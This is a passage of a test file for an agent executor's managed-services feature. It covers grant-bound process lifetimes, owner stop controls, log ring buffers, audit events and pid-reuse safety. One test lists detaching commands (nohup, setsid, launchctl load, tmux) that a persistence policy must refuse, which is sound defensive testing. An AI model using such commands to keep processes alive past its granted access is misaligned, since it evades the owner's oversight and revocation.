import { EventEmitter } from "node:events"
import { mkdtemp, realpath, rm } from "node:fs/promises"
import { tmpdir } from "node:os"
import { join } from "node:path"
import { PassThrough } from "node:stream"
import { afterEach, describe, expect, it, vi } from "vitest"
import { DEFAULT_TERMINAL_LIMIT_MS, MAX_MANAGED_SERVICES, SERVICE_LOG_RING_BYTES, operationArgsSchemas, scopesForOperation, type CommandEnvelope, type Grant } from "../../../../shared/executor-protocol"
import type { EffectiveScope } from "../delegation"
import { GrantStore } from "../grant-store"
import { TerminalCapability, parseProcessList, type TerminalChild, type TerminalProcessInfo } from "../capabilities/terminal"
import { ServiceRing, describeCommand, summarizeArgv, visibleText } from "../capabilities/managed-services"

const token = (n = 1) => Buffer.alloc(16, n).toString("base64url")
const id = (prefix: string, n = 1) => `${prefix}-${token(n)}`
const scope: EffectiveScope = { scopes: ["terminal"] }
const resources: Array<() => Promise<unknown>> = []
const signal = () => new AbortController().signal

class FakeChild extends EventEmitter {
  stdin = new PassThrough(); stdout = new PassThrough(); stderr = new PassThrough()
  constructor(readonly pid: number) { super() }
  exit(code = 0) { this.emit("exit", code, null); this.emit("close", code, null) }
}

interface Options { listFails?: { on: boolean }; standing?: boolean; standingActive?: () => boolean; stubborn?: boolean; settleMs?: number; ledger?: { add(entry: { pid: number; program: string; name: string }): Promise<void>; remove(pid: number): Promise<void> } }
async function setup(options: Options = {}) {
  let now = 1_000_000
  const store = new GrantStore({ autoStartTimers: false, clock: { wallNow: () => now, monotonicNow: () => BigInt(now) * 1_000_000n } })
  const makeGrant = (n: number, standing: boolean): Grant => ({
    version: 1, kind: "grant", grantId: id("grt", n), requestId: id("req", n), requestHash: "1".repeat(64), serverId: "server", deviceId: "mac", profileId: "profile", ownerId: "owner",
    taskId: standing ? "task-a" : `task-${n}`, runId: standing ? "run-a" : `run-${n}`, chatId: "chat", lineageRoot: ["root"], scopes: ["terminal"], approvalId: id("apr", n),
    approvalKind: standing ? "standing" : "in-app+native", issuedAt: now, deadlineAt: now + 43_200_000, durationMs: 43_200_000, endsWithTask: !standing, nonce: token(n), alg: "Ed25519", kid: "mac", signature: Buffer.alloc(64).toString("base64url"),
  }) as Grant
  const grant = makeGrant(1, options.standing === true)
  store.approve(grant, token())
  resources.push(async () => { store.close(); await store.whenIdle() })
  const cwd = await realpath(await mkdtemp(join(tmpdir(), "gora-services-")))
  resources.push(() => rm(cwd, { recursive: true, force: true }))
  const children: FakeChild[] = [], spawns: Array<{ program: string; args: string[]; cwd: string; env: NodeJS.ProcessEnv }> = [], kills: Array<[number, unknown]> = [], audit: Array<Record<string, unknown>> = []
  const gone = new Set<number>()
  // The process table the fake ps shows: the service groups, plus `extra` rows; `replace` swaps the whole table (pid reuse).
  const table = { started: "Fri Nov 27 10:00:00 2026", extra: [] as TerminalProcessInfo[], replace: undefined as TerminalProcessInfo[] | undefined }
  let nextPid = 40_000, changes = 0
  const capability = new TerminalCapability({
    grantStore: store, homeDirectory: cwd, cwdRoots: [cwd], audit: { record: async input => { audit.push(input as never); return {} as never } },
    spawn: (program, args, spawnOptions) => { const child = new FakeChild(nextPid++); children.push(child); spawns.push({ program, args, cwd: spawnOptions.cwd, env: spawnOptions.env }); return child as TerminalChild },
    listProcesses: async () => { if (options.listFails?.on) throw new Error("ps failed"); if (table.replace) return table.replace; return [...children.filter(child => !gone.has(child.pid)).map((child): TerminalProcessInfo => ({ pid: child.pid, ppid: process.pid, pgid: child.pid, name: "node", exe: "/usr/local/bin/node", started: table.started })), ...table.extra.filter(row => !gone.has(row.pid))] },
    kill: (pid, sig) => {
      kills.push([pid, sig])
      const child = children.find(entry => entry.pid === Math.abs(pid))
      if (sig === "SIGKILL" && table.extra.some(row => row.pid === Math.abs(pid) || row.pgid === Math.abs(pid))) for (const row of table.extra) if (row.pid === Math.abs(pid) || (pid < 0 && row.pgid === -pid)) gone.add(row.pid)
      if (sig === 0 && child && gone.has(child.pid)) throw Object.assign(new Error("ESRCH"), { code: "ESRCH" })
      if (sig === "SIGKILL" && child && !options.stubborn) { gone.add(child.pid); child.exit(137) }
    },
    sleep: async () => {}, now: () => now, serviceSettleMs: options.settleMs ?? 5,
    standingActive: options.standingActive, ledger: options.ledger, onServicesChanged: () => { changes++ },
  })
  let n = 10
  const command = (op: string, args: Record<string, unknown>, over: Partial<CommandEnvelope> = {}): CommandEnvelope => ({ version: 1, kind: "cmd", commandId: id("cmd", n++), sessionId: token(), sequence: n, issuedAt: now, expiresAt: now + 60_000, grantId: grant.grantId, agentPath: ["root"], taskId: grant.taskId, runId: grant.runId, scope: "terminal", op, args, ...over }) as CommandEnvelope
  const start = (name = "dev", extra: Record<string, unknown> = {}, over: Partial<CommandEnvelope> = {}, sig = signal()) => capability.execute(command("service.start", { name, argv: ["/bin/sh", "-c", "serve"], ...extra }, over), scope, { signal: sig })
  const data = (result: Awaited<ReturnType<typeof start>>) => { if (!result.ok || !result.data) throw new Error(`not ok: ${JSON.stringify(result)}`); return result.data as Record<string, any> }
  return { options, table, capability, store, grant, children, spawns, kills, audit, command, start, data, gone, makeGrant, advance: (ms: number) => { now += ms }, changes: () => changes }
}
const settle = (ms = 20) => new Promise(resolve => setTimeout(resolve, ms))

afterEach(async () => {
  for (const cleanup of resources.splice(0).reverse()) await cleanup()
  vi.useRealTimers(); vi.restoreAllMocks()
})

describe("service.* schemas", () => {
  const start = operationArgsSchemas["service.start"]
  it("takes a plain name of 1-40 characters and a port 1-65535, and nothing else", () => {
    expect(start.safeParse({ name: "dev", argv: ["/bin/sh"], port: 8090 }).success).toBe(true)
    expect(start.safeParse({ name: "", argv: ["/bin/sh"] }).success).toBe(false)
    expect(start.safeParse({ name: "   ", argv: ["/bin/sh"] }).success).toBe(false)
    expect(start.safeParse({ name: "x".repeat(41), argv: ["/bin/sh"] }).success).toBe(false)
    expect(start.safeParse({ name: "x".repeat(40), argv: ["/bin/sh"] }).success).toBe(true)
    expect(start.safeParse({ name: "a\nb", argv: ["/bin/sh"] }).success).toBe(false)
    expect(start.safeParse({ name: "a\u0007b", argv: ["/bin/sh"] }).success).toBe(false)
    for (const port of [0, 65536, -1, 80.5]) expect(start.safeParse({ name: "dev", argv: ["/bin/sh"], port }).success, String(port)).toBe(false)
    expect(start.safeParse({ name: "dev", argv: ["/bin/sh"], env: { A: "1" } }).success).toBe(false)
    expect(start.safeParse({ name: "dev", argv: [] }).success).toBe(false)
    expect(start.safeParse({ name: "dev", argv: ["/bin/sh"], timeoutMs: 5000 }).success).toBe(false)
  })
  it("logs/stop need a service id; tailBytes is capped by the ring buffer", () => {
    expect(operationArgsSchemas["service.logs"].safeParse({ serviceId: "svc-abcdefghijkl" }).success).toBe(true)
    expect(operationArgsSchemas["service.logs"].safeParse({ serviceId: "nope" }).success).toBe(false)
    expect(operationArgsSchemas["service.logs"].safeParse({ serviceId: "svc-abcdefghijkl", tailBytes: SERVICE_LOG_RING_BYTES + 1 }).success).toBe(false)
    expect(operationArgsSchemas["service.stop"].safeParse({ serviceId: "svc-abcdefghijkl" }).success).toBe(true)
    expect(operationArgsSchemas["service.list"].safeParse({}).success).toBe(true)
    expect(operationArgsSchemas["service.list"].safeParse({ x: 1 }).success).toBe(false)
  })
  it("belongs to the terminal scope (and computer.full), no other", () => {
    for (const op of ["service.start", "service.list", "service.logs", "service.stop"] as const) expect(scopesForOperation(op)).toEqual(["terminal", "computer.full"])
  })
})

describe("service.start", () => {
  it("starts exactly like terminal.spawn (no shell, cwd in the home, same env) and answers with a serviceId once it is up", async () => {
    const f = await setup()
    const result = await f.start("Dev server", { port: 8090 })
    const data = f.data(result)
    expect(data).toMatchObject({ name: "Dev server", port: 8090, pid: 40_000 })
    expect(data.serviceId).toMatch(/^svc-[A-Za-z0-9_-]{8,64}$/)
    expect(typeof data.startedAt).toBe("number")
    expect(String(data.note)).toContain("service.stop")
    expect(f.spawns[0]).toMatchObject({ program: expect.stringMatching(/\/(sh|dash|bash)$/), args: ["-c", "serve"], env: { LANG: "C", GIT_TERMINAL_PROMPT: "0" } })
    expect(f.audit.find(entry => entry.event === "service.started")).toMatchObject({ commandClass: "service.start", scope: "terminal", outcome: "success" })
    expect(f.changes()).toBeGreaterThan(0)
  })

  it("applies the same persistence policy to the argv: nohup, setsid, launchctl, tmux stay refused and nothing spawns", async () => {
    const f = await setup()
    for (const [argv, rule] of [[["nohup", "/bin/sleep", "30"], "detached-job"], [["/bin/sh", "-c", "setsid server &"], "detached-job"], [["/bin/sh", "-c", "launchctl load x.plist"], "launch-service"], [["tmux", "new", "-d"], "terminal-session"]] as const) {
      expect(await f.capability.execute(f.command("service.start", { name: "x", argv: [...argv] }), scope, { signal: signal() })).toMatchObject({ ok: false, code: "PERSISTENCE_REJECTED", rule })
    }
    expect(f.spawns).toEqual([])
    expect(f.capability.listServices()).toEqual([])
  })

  it("refuses without the terminal scope", async () => {
    const f = await setup()
    const denied = await f.capability.execute(f.command("service.start", { name: "x", argv: ["/bin/sh"] }), { scopes: ["files.rw"] }, { signal: signal() })
    expect(denied).toMatchObject({ ok: false, code: "SCOPE_DENIED" })
    expect(f.spawns).toEqual([])
    const wrong = await f.capability.execute(f.command("service.start", { name: "x", argv: ["/bin/sh"] }, { scope: "files.rw" } as never), { scopes: ["terminal", "files.rw"] }, { signal: signal() })
    expect(wrong).toMatchObject({ ok: false, code: "SCOPE_DENIED" })
  })

  it("a process that ends within the settle window is reported with its exit code and output, and is not listed", async () => {
    const f = await setup({ settleMs: 200 })
    const pending = f.start("crashy")
    await settle(5)
    f.children[0]!.stdout.write("Error: address already in use :8090\n")
    await settle(5)
    f.gone.add(40_000); f.children[0]!.exit(1)
    const result = await pending
    expect(result).toMatchObject({ ok: false, code: "SERVICE_FAILED", details: { exitCode: 1 } })
    expect(String((result as unknown as { details: { output: string; message: string } }).details.output)).toContain("address already in use")
    expect(String((result as unknown as { details: { message: string } }).details.message)).toMatch(/ended right after it started/)
    expect(f.capability.listServices()).toEqual([])
    expect(f.capability.hasRunningServices()).toBe(false)
  })

  it("the call being cancelled while it settles stops what it started (nothing was promised)", async () => {
    const f = await setup({ settleMs: 200 })
    const controller = new AbortController()
    const pending = f.start("x", {}, {}, controller.signal)
    await settle(5)
    controller.abort()
    expect(await pending).toMatchObject({ ok: false })
    expect(f.kills).toContainEqual([-40_000, "SIGTERM"])
    expect(f.capability.listServices()).toEqual([])
  })

  it("at most 8 services: the 9th is refused with SERVICE_LIMIT and a sentence the model can act on; stopping one frees a slot", async () => {
    const f = await setup()
    const ids: string[] = []
    for (let i = 0; i < MAX_MANAGED_SERVICES; i++) ids.push(f.data(await f.start(`s${i}`)).serviceId)
    const refused = await f.start("ninth")
    expect(refused).toMatchObject({ ok: false, code: "SERVICE_LIMIT" })
    expect(String((refused as unknown as { details: { message: string } }).details.message)).toMatch(/service\.stop/)
    expect(f.spawns).toHaveLength(MAX_MANAGED_SERVICES)
    expect((await f.capability.stopService(ids[0]!)).ok).toBe(true)
    expect(f.data(await f.start("ninth")).serviceId).toBeTruthy()
  })

  it("two quick starts cannot both pass the cap", async () => {
    const f = await setup()
    for (let i = 0; i < MAX_MANAGED_SERVICES - 1; i++) await f.start(`s${i}`)
    const [a, b] = await Promise.all([f.start("a"), f.start("b")])
    expect([a.ok, b.ok].filter(Boolean)).toHaveLength(1)
  })
})

describe("a service is not bound to the run and has no time limit", () => {
  it("the run's abort signal after the call returned does NOT stop it", async () => {
    const f = await setup()
    const controller = new AbortController()
    const data = f.data(await f.start("dev", {}, {}, controller.signal))
    controller.abort()
    await settle(10)
    expect(f.kills).toEqual([])
    expect(f.capability.listServices()[0]).toMatchObject({ serviceId: data.serviceId, state: "running" })
  })

  it("the 60-minute terminal limit does not apply: no timer of an hour or more is armed for it", async () => {
    const timers = vi.spyOn(globalThis, "setTimeout")
    const f = await setup()
    f.data(await f.start("dev"))
    await settle(30)
    expect(timers.mock.calls.some(call => typeof call[1] === "number" && call[1] >= 60 * 60_000)).toBe(false)
    expect(timers.mock.calls.some(call => call[1] === DEFAULT_TERMINAL_LIMIT_MS)).toBe(false)
    expect(f.kills.filter(([, sig]) => sig === "SIGTERM")).toEqual([])
    expect(f.capability.listServices()[0]!.state).toBe("running")
    // terminal.spawn arms exactly that timer.
    const spawned = await f.capability.execute(f.command("terminal.spawn", { argv: ["/bin/sh"] }), scope, { signal: signal() })
    expect(timers.mock.calls.some(call => call[1] === DEFAULT_TERMINAL_LIMIT_MS)).toBe(true)
    f.gone.add(40_001); f.children[1]!.exit(0)
    if (spawned.ok) await spawned.completion
  })
})

describe("service lifetime tied to the grant", () => {
  it("ending (revoking) the grant stops the service with stopReason access-ended and kills the whole group", async () => {
    const f = await setup()
    const data = f.data(await f.start("dev"))
    f.store.revoke(f.grant.grantId)
    await f.store.whenIdle(); await settle()
    expect(f.kills).toContainEqual([-40_000, "SIGTERM"])
    expect(f.kills).toContainEqual([-40_000, "SIGKILL"])
    expect(f.capability.listServices()[0]).toMatchObject({ serviceId: data.serviceId, state: "stopped", stopReason: "access-ended" })
    expect(f.audit.find(entry => entry.event === "service.stopped")).toMatchObject({ commandClass: "service.start", outcome: "cancelled" })
  })

  it("a task grant's service also ends when the connection is suspended (Mac sleep, lost link)", async () => {
    const f = await setup()
    f.data(await f.start("dev"))
    f.store.suspendForSleep()
    await f.store.whenIdle(); await settle()
    expect(f.capability.listServices()[0]).toMatchObject({ state: "stopped", stopReason: "access-ended" })
  })

  it("under STANDING access it survives a suspension (reconnect, sleep) and the grant ending by retirement or expiry; revocation still kills it", async () => {
    let standingOn = true
    const f = await setup({ standing: true, standingActive: () => standingOn })
    f.data(await f.start("dev"))
    f.store.suspendForSleep()
    f.store.end(f.grant.grantId, "DISCONNECTED")
    await f.store.whenIdle(); await settle()
    expect(f.kills).toEqual([])
    expect(f.capability.listServices()[0]).toMatchObject({ state: "running" })
    // The carrying grant is gone: a later grant of the same standing mode can still list, read and stop it.
    const second = f.makeGrant(2, true)
    f.store.approve(second, token(2))
    const view = await f.capability.execute(f.command("service.list", {}, { grantId: second.grantId, sessionId: token(2) }), scope, { signal: signal() })
    expect(view.ok && (view.data as { services: unknown[] }).services).toHaveLength(1)
    // Standing access ends: the owner (lifecycle) stops the services standing mode was carrying.
    standingOn = false
    expect(await f.capability.stopStandingServices("access-ended")).toEqual([])
    expect(f.capability.listServices()[0]).toMatchObject({ state: "stopped", stopReason: "access-ended" })
  })

  it("standing: revoking the grant (the owner's Stop) kills it", async () => {
    const f = await setup({ standing: true, standingActive: () => true })
    f.data(await f.start("dev"))
    f.store.revoke(f.grant.grantId)
    await f.store.whenIdle(); await settle()
    expect(f.capability.listServices()[0]).toMatchObject({ state: "stopped", stopReason: "access-ended" })
  })

  it("standing but the mode is already off: a suspension kills it like any task grant", async () => {
    const f = await setup({ standing: true, standingActive: () => false })
    f.data(await f.start("dev"))
    f.store.suspendForSleep()
    await f.store.whenIdle(); await settle()
    expect(f.capability.listServices()[0]).toMatchObject({ state: "stopped", stopReason: "access-ended" })
  })
})

describe("owner controls", () => {
  it("stop-all stops every service; a per-service stop stops only that one", async () => {
    const f = await setup()
    const a = f.data(await f.start("a")), b = f.data(await f.start("b")), c = f.data(await f.start("c"))
    expect(await f.capability.stopService(b.serviceId, "owner-stop")).toEqual({ ok: true })
    const rows = Object.fromEntries(f.capability.listServices().map(row => [row.serviceId, row]))
    expect(rows[b.serviceId]).toMatchObject({ state: "stopped", stopReason: "owner-stop" })
    expect(rows[a.serviceId]!.state).toBe("running"); expect(rows[c.serviceId]!.state).toBe("running")
    expect(await f.capability.stopServices("owner-stop")).toEqual([])
    expect(f.capability.hasRunningServices()).toBe(false)
    expect(f.capability.listServices().map(row => row.stopReason)).toEqual(["owner-stop", "owner-stop", "owner-stop"])
  })

  it("quitting: stopServices(app-quit) leaves no survivors, or reports them as terminal does", async () => {
    const f = await setup()
    f.data(await f.start("a")); f.data(await f.start("b"))
    expect(await f.capability.stopServices("app-quit")).toEqual([])
    expect(f.capability.listServices().every(row => row.stopReason === "app-quit")).toBe(true)
    const stubborn = await setup({ stubborn: true })
    stubborn.data(await stubborn.start("stuck"))
    const survivors = await stubborn.capability.stopServices("app-quit")
    expect(survivors).toEqual([{ pid: 40_000, name: "node" }])
    expect(stubborn.audit.find(entry => entry.event === "service.stopped")).toMatchObject({ outcome: "unknown", reasonCode: "UNCANCELLABLE" })
  })

  it("an unknown id is not stopped", async () => {
    const f = await setup()
    expect(await f.capability.stopService("svc-doesnotexist")).toEqual({ ok: false })
  })
})

describe("service.list / service.logs / service.stop from the agent", () => {
  it("list shows id, name, summary, cwd, port, pid, startedAt, state and the last output lines", async () => {
    const f = await setup()
    const data = f.data(await f.start("dev", { port: 5173, argv: ["/bin/sh", "-c", "npm run dev\necho second line"] }))
    f.children[0]!.stdout.write("ready on :5173\nline two\n")
    await settle()
    const listed = await f.capability.execute(f.command("service.list", {}), scope, { signal: signal() })
    const service = (listed.ok ? (listed.data as { services: Array<Record<string, any>> }).services[0] : undefined)! as Record<string, any>
    expect(service).toMatchObject({ serviceId: data.serviceId, name: "dev", port: 5173, pid: 40_000, state: "running", summary: "/bin/sh -c npm run dev↵echo second line", command: "/bin/sh -c npm run dev↵echo second line" })
    expect(typeof service.startedAt).toBe("number"); expect(service.cwd).toBeTruthy()
    expect(service.tail).toContain("ready on :5173")
    expect(service.summary).not.toContain("\n")
  })

  it("logs returns the ring buffer tail and never more than the ring holds", async () => {
    const f = await setup()
    const data = f.data(await f.start("dev"))
    f.children[0]!.stdout.write(Buffer.alloc(SERVICE_LOG_RING_BYTES + 100_000, "a"))
    f.children[0]!.stderr.write("the very end")
    await settle(30)
    const logs = await f.capability.execute(f.command("service.logs", { serviceId: data.serviceId, tailBytes: SERVICE_LOG_RING_BYTES }), scope, { signal: signal() })
    const output = String(logs.ok && (logs.data as { output: string }).output)
    expect(output.length).toBeLessThanOrEqual(SERVICE_LOG_RING_BYTES)
    expect(output.endsWith("the very end")).toBe(true)
    const small = await f.capability.execute(f.command("service.logs", { serviceId: data.serviceId, tailBytes: 12 }), scope, { signal: signal() })
    expect(small.ok && (small.data as { output: string }).output).toBe("the very end")
  })

  it("stop returns the completion; stopping twice says it had already ended", async () => {
    const f = await setup()
    const data = f.data(await f.start("dev"))
    const stopped = await f.capability.execute(f.command("service.stop", { serviceId: data.serviceId }), scope, { signal: signal() })
    expect(stopped).toMatchObject({ ok: true, data: { serviceId: data.serviceId, state: "stopped", stopReason: "agent-stop" } })
    const again = await f.capability.execute(f.command("service.stop", { serviceId: data.serviceId }), scope, { signal: signal() })
    expect(again).toMatchObject({ ok: true, data: { state: "stopped", note: "It had already ended." } })
    expect(await f.capability.execute(f.command("service.stop", { serviceId: "svc-nonexistent1" }), scope, { signal: signal() })).toMatchObject({ ok: false, code: "SERVICE_NOT_FOUND" })
  })

  it("stop reports survivors when the group cannot be killed", async () => {
    const f = await setup({ stubborn: true })
    const data = f.data(await f.start("dev"))
    const stopped = await f.capability.execute(f.command("service.stop", { serviceId: data.serviceId }), scope, { signal: signal() })
    expect(stopped).toMatchObject({ ok: false, code: "UNCANCELLABLE", details: { survivors: [{ pid: 40_000 }] } })
  })

  it("another run of the owner under a standing grant may list, read logs and stop (a later chat: «останови сервер»)", async () => {
    const f = await setup({ standing: true, standingActive: () => true })
    const data = f.data(await f.start("dev"))
    const other = { agentPath: ["root", "other-run"], taskId: "task-b", runId: "run-b" } as Partial<CommandEnvelope>
    expect((await f.capability.execute(f.command("service.list", {}, other), scope, { signal: signal() })).ok).toBe(true)
    expect((await f.capability.execute(f.command("service.logs", { serviceId: data.serviceId }, other), scope, { signal: signal() })).ok).toBe(true)
    expect(await f.capability.execute(f.command("service.stop", { serviceId: data.serviceId }, other), scope, { signal: signal() })).toMatchObject({ ok: true, data: { state: "stopped" } })
  })

  it("a task grant of ANOTHER run is not valid for this run's command: no list, no stop", async () => {
    const f = await setup()
    f.data(await f.start("dev"))
    const foreign = await f.capability.execute(f.command("service.list", {}, { runId: "run-other", taskId: "task-other" } as never), scope, { signal: signal() })
    expect(foreign).toMatchObject({ ok: false, code: "WRONG_TASK" })
  })

  it("list/logs/stop are refused without terminal scope", async () => {
    const f = await setup()
    const data = f.data(await f.start("dev"))
    for (const [op, args] of [["service.list", {}], ["service.logs", { serviceId: data.serviceId }], ["service.stop", { serviceId: data.serviceId }]] as const)
      expect(await f.capability.execute(f.command(op, args), { scopes: ["files.rw"] }, { signal: signal() }), op).toMatchObject({ ok: false, code: "SCOPE_DENIED" })
    expect(f.capability.listServices()[0]!.state).toBe("running")
  })
})

describe("a service that ends by itself", () => {
  it("is recorded (state, exit code, audit service.exited) and never restarted", async () => {
    const f = await setup()
    const data = f.data(await f.start("dev"))
    f.children[0]!.stdout.write("fatal: out of memory\n")
    await settle(5)
    f.gone.add(40_000); f.children[0]!.exit(137)
    await settle(30)
    expect(f.capability.listServices()[0]).toMatchObject({ serviceId: data.serviceId, state: "exited", exitCode: 137 })
    expect(f.capability.listServices()[0]!.stopReason).toBeUndefined()
    expect(f.capability.listServices()[0]!.tail).toContain("out of memory")
    expect(f.audit.find(entry => entry.event === "service.exited")).toMatchObject({ exitCode: 137, outcome: "error", commandClass: "service.start" })
    expect(f.spawns).toHaveLength(1)
    expect(JSON.stringify(f.audit)).not.toContain("out of memory")
  })

  it("exited services stay listed (the last 10, 30 minutes), then are forgotten", async () => {
    const f = await setup()
    for (let i = 0; i < 12; i++) {
      f.data(await f.start(`s${i}`))
      f.gone.add(40_000 + i); f.children[i]!.exit(0)
      await settle(15)
      f.advance(1000)
    }
    expect(f.capability.listServices()).toHaveLength(10)
    expect(f.capability.listServices().map(row => row.name)).toContain("s11")
    expect(f.capability.listServices().map(row => row.name)).not.toContain("s0")
    f.advance(31 * 60_000)
    expect(f.capability.listServices()).toEqual([])
  })
})

describe("terminal.spawn is untouched", () => {
  it("still ends with the run and still carries the time limit", async () => {
    const f = await setup()
    const controller = new AbortController()
    const started = await f.capability.execute(f.command("terminal.spawn", { argv: ["/bin/sh"] }), scope, { signal: controller.signal })
    if (!started.ok || !started.completion) throw new Error("no completion")
    controller.abort()
    expect(await started.completion).toMatchObject({ outcome: "cancelled", stopReason: "run-cancelled" })
  })
})

describe("managed-services helpers", () => {
  it("the ring keeps the newest bytes and counts everything written", () => {
    const ring = new ServiceRing(10)
    ring.append(Buffer.from("0123456789")); ring.append(Buffer.from("abc"))
    expect(ring.tail(100)).toBe("3456789abc"); expect(ring.size).toBe(10); expect(ring.totalBytes).toBe(13)
    ring.append(Buffer.alloc(50, "z"))
    expect(ring.tail(100)).toBe("zzzzzzzzzz"); expect(ring.totalBytes).toBe(63)
  })
  it("summarizes argv as one capped line", () => {
    expect(summarizeArgv(["/bin/zsh", "-lc", "cd app\nnpm run dev"])).toBe("/bin/zsh -lc cd app↵npm run dev")
    expect(summarizeArgv(["x".repeat(500)]).length).toBe(120)
  })
})

describe("review fixes: leftovers, task completion, visible command", () => {
  it("a service under a task grant outlives the end of the task, and the owner's Stop still stops it", async () => {
    const f = await setup()
    const data = f.data(await f.start("dev"))
    f.store.taskCompleted(f.grant.grantId, f.grant.runId)
    await settle()
    expect(f.kills.some(([, sig]) => sig === "SIGKILL")).toBe(false)
    expect(f.capability.listServices()).toMatchObject([{ serviceId: data.serviceId, state: "running" }])
    expect(f.capability.hasRunningServices()).toBe(true)
    expect(await f.capability.stopServices("owner-stop")).toEqual([])
    expect(f.capability.listServices()[0]).toMatchObject({ state: "stopped", stopReason: "owner-stop" })
  })

  it("a revoked task grant still stops its service", async () => {
    const f = await setup()
    f.data(await f.start("dev"))
    f.store.revoke(f.grant.grantId)
    await settle()
    expect(f.capability.listServices()[0]).toMatchObject({ state: "stopped", stopReason: "access-ended" })
  })

  it("a stop that leaves processes behind keeps the service listed with its survivors, counted, and not pruned", async () => {
    const f = await setup({ stubborn: true })
    const data = f.data(await f.start("dev"))
    expect(await f.capability.stopService(data.serviceId)).toMatchObject({ ok: false, survivors: [{ pid: 40_000 }] })
    expect(f.capability.listServices()[0]).toMatchObject({ state: "stopped", survivors: [{ pid: 40_000, name: "node" }] })
    expect(f.capability.hasRunningServices()).toBe(true)
    f.advance(3 * 3_600_000)
    expect(f.capability.listServices()).toHaveLength(1)
    for (let i = 0; i < 11; i++) { const other = await setup(); other.data(await other.start("x")); await other.capability.stopServices("owner-stop") }
    expect(f.capability.listServices()).toHaveLength(1)
  })

  it("leftovers count against the cap of services", async () => {
    const f = await setup({ stubborn: true })
    for (let i = 0; i < MAX_MANAGED_SERVICES; i++) { const d = f.data(await f.start(`s${i}`)); await f.capability.stopService(d.serviceId) }
    expect(await f.start("one more")).toMatchObject({ ok: false, code: "SERVICE_LIMIT" })
  })

  it("a second Stop sends NO signal: the row stays while the processes live and goes once they are gone", async () => {
    const f = await setup({ stubborn: true })
    const data = f.data(await f.start("dev"))
    await f.capability.stopService(data.serviceId)
    expect(f.capability.listServices()[0]!.survivors).toHaveLength(1)
    f.kills.length = 0
    expect(await f.capability.stopService(data.serviceId)).toMatchObject({ ok: false, survivors: [{ pid: 40_000 }] })
    expect(f.capability.listServices()[0]!.survivors).toHaveLength(1)
    f.gone.add(40_000)
    expect(await f.capability.stopService(data.serviceId)).toEqual({ ok: true })
    expect(f.kills).toEqual([])
    expect(f.capability.listServices()[0]!.survivors).toBeUndefined()
    expect(f.capability.hasRunningServices()).toBe(false)
  })

  const T1 = "Fri Nov 27 10:00:00 2026", T2 = "Fri Nov 27 14:31:07 2026"
  it("a second Stop never signals a pid that now belongs to another process (start time differs), nor its children", async () => {
    const f = await setup({ stubborn: true })
    f.table.extra.push({ pid: 41_000, ppid: 40_000, pgid: 41_000, name: "node", exe: "/usr/local/bin/node", started: T1 })
    const data = f.data(await f.start("dev"))
    await f.capability.stopService(data.serviceId)
    expect(f.capability.listServices()[0]!.survivors).toHaveLength(2)
    // Hours later the same numbers are an editor and its helper; the leader's pid is reused too.
    f.table.replace = [
      { pid: 40_000, ppid: 1, pgid: 40_000, name: "Electron", exe: "/Applications/Editor.app/Contents/MacOS/Electron", started: T2 },
      { pid: 41_000, ppid: 1, pgid: 777, name: "Editor Helper", exe: "/Applications/Editor.app/Contents/Helper", started: T2 },
      { pid: 41_001, ppid: 41_000, pgid: 777, name: "child", exe: "/bin/child", started: T2 },
      { pid: 40_002, ppid: 40_000, pgid: 40_000, name: "helper", exe: "/bin/helper", started: T2 },
    ]
    f.options.stubborn = false
    const before = f.kills.length
    await f.capability.stopService(data.serviceId)
    expect(f.kills.slice(before)).toEqual([])
    expect(f.capability.hasRunningServices()).toBe(false)
  })

  it("a survivor row may be dismissed only after a look found the processes still alive; dismissing signals nothing, frees the cap and audits", async () => {
    const calls: string[] = []
    const f = await setup({ stubborn: true, ledger: { add: async entry => { calls.push(`add:${entry.pid}`) }, remove: async pid => { calls.push(`remove:${pid}`) } } })
    f.table.extra.push({ pid: 41_000, ppid: 40_000, pgid: 41_000, name: "node", exe: "/usr/local/bin/node", started: T1 })
    const data = f.data(await f.start("dev"))
    await f.capability.stopService(data.serviceId)
    expect(f.capability.listServices()[0]!.canDismiss).toBeUndefined()
    expect(await f.capability.dismissService(data.serviceId)).toBe(false)
    f.kills.length = 0
    await f.capability.stopService(data.serviceId)
    expect(f.capability.listServices()[0]).toMatchObject({ canDismiss: true, survivors: [{ pid: 40_000 }, { pid: 41_000 }] })
    expect(f.capability.hasRunningServices()).toBe(true)
    expect(await f.capability.dismissService(data.serviceId)).toBe(true)
    expect(f.kills).toEqual([])
    expect(f.capability.listServices()[0]!.survivors).toBeUndefined()
    expect(f.capability.hasRunningServices()).toBe(false)
    expect(calls).toEqual(["add:40000", "remove:40000"])
    expect(f.audit.some(row => row.event === "service.leftover.dismissed")).toBe(true)
  })

  it("parses real macOS and Linux ps output (lstart, comm) and treats unreadable output as a failure", () => {
    const mac = [
      "    1     0     1 Thu Nov 20 08:12:01 2026 /sbin/launchd",
      " 5000   731  5000 Fri Nov 27 10:00:00 2026 /usr/local/bin/node",
      " 5001  5000  5000 Sat Nov  7 09:03:11 2026 /Applications/Visual Studio Code.app/Contents/MacOS/Electron",
      "",
    ].join("\n")
    expect(parseProcessList(mac)).toEqual([
      { pid: 1, ppid: 0, pgid: 1, started: "Thu Nov 20 08:12:01 2026", exe: "/sbin/launchd", name: "launchd" },
      { pid: 5000, ppid: 731, pgid: 5000, started: "Fri Nov 27 10:00:00 2026", exe: "/usr/local/bin/node", name: "node" },
      { pid: 5001, ppid: 5000, pgid: 5000, started: "Sat Nov 7 09:03:11 2026", exe: "/Applications/Visual Studio Code.app/Contents/MacOS/Electron", name: "Electron" },
    ])
    const linux = "    1     0     1 Thu Nov 20 08:12:01 2026 systemd\n 5000   731  5000 Fri Nov 27 10:00:00 2026 node\n 5002  5000  5000 Sat Nov  7 09:03:11 2026 tmux: server\n"
    expect(parseProcessList(linux).map(row => [row.pid, row.started, row.name])).toEqual([[1, "Thu Nov 20 08:12:01 2026", "systemd"], [5000, "Fri Nov 27 10:00:00 2026", "node"], [5002, "Sat Nov 7 09:03:11 2026", "tmux: server"]])
    expect(() => parseProcessList("ps: illegal option -- x\nusage: ps [-AaCcEefhjlMmrSTvwXx]\n")).toThrow()
    expect(parseProcessList("")).toEqual([])
    expect(parseProcessList("garbage line\n 5000   731  5000 Fri Nov 27 10:00:00 2026 node\n")).toHaveLength(1)
  })

  it("parses the exact lines captured on a real Mac (comm is a full or a relative path, lstart pads the day)", () => {
    expect(parseProcessList("23400 75868 23400 Thu Nov 26 23:58:23 2026     /bin/zsh\n")).toEqual([{ pid: 23400, ppid: 75868, pgid: 23400, started: "Thu Nov 26 23:58:23 2026", exe: "/bin/zsh", name: "zsh" }])
